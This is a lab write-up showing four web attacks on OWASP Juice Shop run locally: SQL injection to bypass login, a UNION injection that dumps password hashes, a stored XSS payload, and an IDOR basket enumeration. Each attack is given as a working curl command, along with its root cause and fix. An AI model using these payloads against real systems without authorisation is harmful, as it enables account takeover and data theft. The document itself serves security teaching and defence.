# OWASP Juice Shop — four classic web attacks, and how to stop each

A short, reproducible walkthrough of four vulnerabilities in a deliberately
vulnerable app ([OWASP Juice Shop](https://owasp.org/www-project-juice-shop/)),
run locally against `http://localhost:3000`. Each section states the attack, a
command that proves it, the root cause, and the fix — the DevSecOps half matters
as much as the exploit.

> Legal note: Juice Shop is intentionally vulnerable and was run on my own
> machine. Never run these against a system you are not authorized to test.

## 1. SQL injection — authentication bypass

Logging in as admin without the password:

```bash
curl -s -X POST http://localhost:3000/rest/user/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"'"'"' OR 1=1--","password":"anything"}'
# -> returns the admin JWT
```

The backend builds the query by concatenating input:

```sql
SELECT * FROM Users WHERE email = '' OR 1=1--' AND password = '...'
```

`'` closes the string, `OR 1=1` is always true, `--` comments out the password
check. The app returns the first row (admin) and its token.

**Root cause:** input treated as code. **Fix:** parameterized queries /
prepared statements, so `'` is a literal, never syntax.

## 2. SQL injection — UNION data exfiltration

Bypassing login reads one row; `UNION` reads a whole other table. The product
search is injectable. The Products table has 10 columns, found by widening the
column count until the "same number of result columns" error disappears:

```bash
curl -s -G http://localhost:3000/rest/products/search \
  --data-urlencode "q=x')) UNION SELECT '1',email,password,'4','5','6','7','8','9','10' FROM Users--"
# -> 24 users: email + MD5 password hash
```

The admin hash `0192023a7bbd73250516f069df18b500` is `MD5("admin123")`, crackable
instantly with a rainbow table.

**Root causes:** (1) concatenated input, (2) verbose SQL errors leaked the
schema, (3) unsalted MD5 for passwords. **Fixes:** parameterized queries, hide
database errors from clients, hash with bcrypt/argon2.

## 3. Stored XSS

Reusing the admin token from #1 to store a payload in a product review:

```bash
curl -s -X PUT http://localhost:3000/rest/products/1/reviews \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"message":"<iframe src=\"javascript:alert(`xss`)\">","author":"pentest"}'
# -> 201 Created; the payload is stored and returned verbatim, unescaped
```

Every user who opens that product runs the attacker's script.

**Root cause:** HTML not escaped on output. **Fixes:** context-aware output
encoding (`<` -> `&lt;`), and a `Content-Security-Policy` header so the browser
refuses to execute injected script even if one slips through.

## 4. IDOR / Broken Object Level Authorization

One token (user 1) reads other users' baskets by changing the id:

```bash
for id in 1 2 3 4 5; do
  curl -s http://localhost:3000/rest/basket/$id -H "Authorization: Bearer $TOKEN"
done
# -> baskets owned by userId 1, 2, 3, 11, 16
```

**Root cause:** the server checks that you are *authenticated*, not that you are
*authorized* for that object. **Fix:** every object lookup scopes to the caller
(`WHERE UserId = token.userId`). OWASP API Security #1.

## The pattern

| # | Attack | OWASP | Root cause | Defense |
|---|---|---|---|---|
| 1 | SQLi login bypass | A03 Injection | input as code | parameterized queries |
| 2 | SQLi UNION dump | A03 Injection | + verbose errors, MD5 | + hide errors, bcrypt |
| 3 | Stored XSS | A03 Injection | HTML not escaped | output encoding + CSP |
| 4 | IDOR / BOLA | A01 Broken Access | authn != authz | scope every lookup |

Almost all of it is one mistake — trusting input, and confusing *authenticate*
with *authorize*. The defenses are half application code, half infrastructure
(CSP, a WAF such as CrowdSec, suppressed error output): the DevSecOps seam.
